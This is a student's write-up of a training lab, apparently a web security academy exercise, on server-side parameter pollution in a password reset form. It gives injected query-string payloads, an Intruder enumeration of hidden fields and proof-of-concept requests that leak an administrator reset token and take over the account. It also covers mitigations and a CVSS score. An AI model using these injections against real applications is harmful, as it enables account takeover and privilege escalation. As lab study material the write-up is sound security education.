# Exploiting Server-Side Parameter Pollution in a Query String

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image-1.png)

## Description

The application is vulnerable to Server-Side Parameter Pollution (SSPP) during the password reset process. User-supplied input is incorporated into a server-side API request without proper validation or sanitization.

By injecting URL query syntax into the username parameter, an attacker can manipulate parameters used internally by the backend API. Through error-message analysis and parameter enumeration, an attacker can discover hidden API parameters and retrieve sensitive information.

In this lab, the vulnerability is exploited to obtain the administrator's password reset token, reset the administrator account password, gain administrative access, and delete the user `carlos`.

---

## Steps to Exploit

### Phase 1: Analyze the Password Reset Functionality

1. Navigate to the password reset page.
2. Submit a password reset request for:

```text
administrator
```

3. Intercept the request using Burp Suite.
4. Locate the request:

```http
POST /forgot-password
```

5. Send the request to Burp Repeater.

---

### Phase 2: Confirm Parameter Pollution

6. Change the username value to an invalid username:

```text
administratorx
```

7. Observe the response:

```text
Invalid username
```

8. Inject a URL-encoded parameter:

```text
administrator%26x=y
```

9. Observe the response:

```text
Parameter is not supported
```

This suggests that the backend interprets the injected parameter separately.

---

### Phase 3: Discover Hidden Parameters

10. Attempt query truncation using:

```text
administrator%23
```

11. Observe the response:

```text
Field not specified
```

12. Inject a field parameter:

```text
administrator%26field=x%23
```

13. Observe the response:

```text
Invalid field
```

This confirms that the backend recognizes a parameter named `field`.

---

### Phase 4: Enumerate Valid Field Names

14. Send the request to Burp Intruder.
15. Configure the payload position:

```text
username=administrator%26field=§x§%23
```

16. Load the built-in payload list:

```text
Server-side variable names
```

17. Start the attack.
18. Review the responses.
19. Observe that the following values return successful responses:

```text
username
email
```

20. Confirm that `email` is a valid field value:

```text
username=administrator%26field=email%23
```

---

### Phase 5: Retrieve Password Reset Token

21. Review the JavaScript file:

```text
/static/js/forgotPassword.js
```

22. Observe the password reset endpoint:

```javascript
/forgot-password?reset_token=${resetToken}
```

23. Change the field value to:

```text
reset_token
```

24. Submit the request:

```text
username=administrator%26field=reset_token%23
```

25. Observe that the response contains the administrator password reset token.
26. Record the token value.

---

### Phase 6: Reset Administrator Password

27. Browse to:

```text
/forgot-password?reset_token=<retrieved-token>
```

28. Set a new administrator password.
29. Log in as administrator.
30. Access the administrative panel.
31. Delete the user:

```text
carlos
```

32. The lab is solved successfully.

---

## Proof of Concept

### Initial Injection

```http
POST /forgot-password HTTP/1.1

username=administrator%26x=y
```

### Hidden Parameter Discovery

```http
POST /forgot-password HTTP/1.1

username=administrator%26field=x%23
```

### Valid Field Enumeration

```http
POST /forgot-password HTTP/1.1

username=administrator%26field=email%23
```

### Token Extraction

```http
POST /forgot-password HTTP/1.1

username=administrator%26field=reset_token%23
```

### Response

```text
123456789abcdef
```

### Password Reset

```http
GET /forgot-password?reset_token=123456789abcdef HTTP/1.1
```

### Result

```text
Administrator password reset successful.
Administrative access obtained.
User carlos deleted successfully.
```

---

## Impact

- Unauthorized access to sensitive backend functionality.
- Disclosure of password reset tokens.
- Account takeover of privileged users.
- Privilege escalation to administrator accounts.
- Unauthorized modification of application data.
- Complete compromise of administrative functionality.

---

## Mitigation / Remediation

1. Properly validate and sanitize user-controlled parameters.
2. Use parameterized API requests where possible.
3. Prevent query-string injection into backend requests.
4. Implement strict allow-lists for accepted parameters.
5. Avoid exposing sensitive values through API responses.
6. Use secure password reset workflows.
7. Conduct regular API security assessments and penetration testing.

---

## CVSS Score

**CVSS v3.1 Score: 9.1 (Critical)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through HTTP requests)

**Attack Complexity:** Low (Simple parameter manipulation)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Password reset tokens disclosed)

**Integrity Impact:** High (Administrator account takeover)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to Server-Side Parameter Pollution because user input is incorporated into backend API requests without proper validation. By manipulating server-side parameters and leveraging API error messages, an attacker can retrieve password reset tokens and take over privileged accounts. Proper input validation, secure API design, and strict parameter handling are required to prevent exploitation.
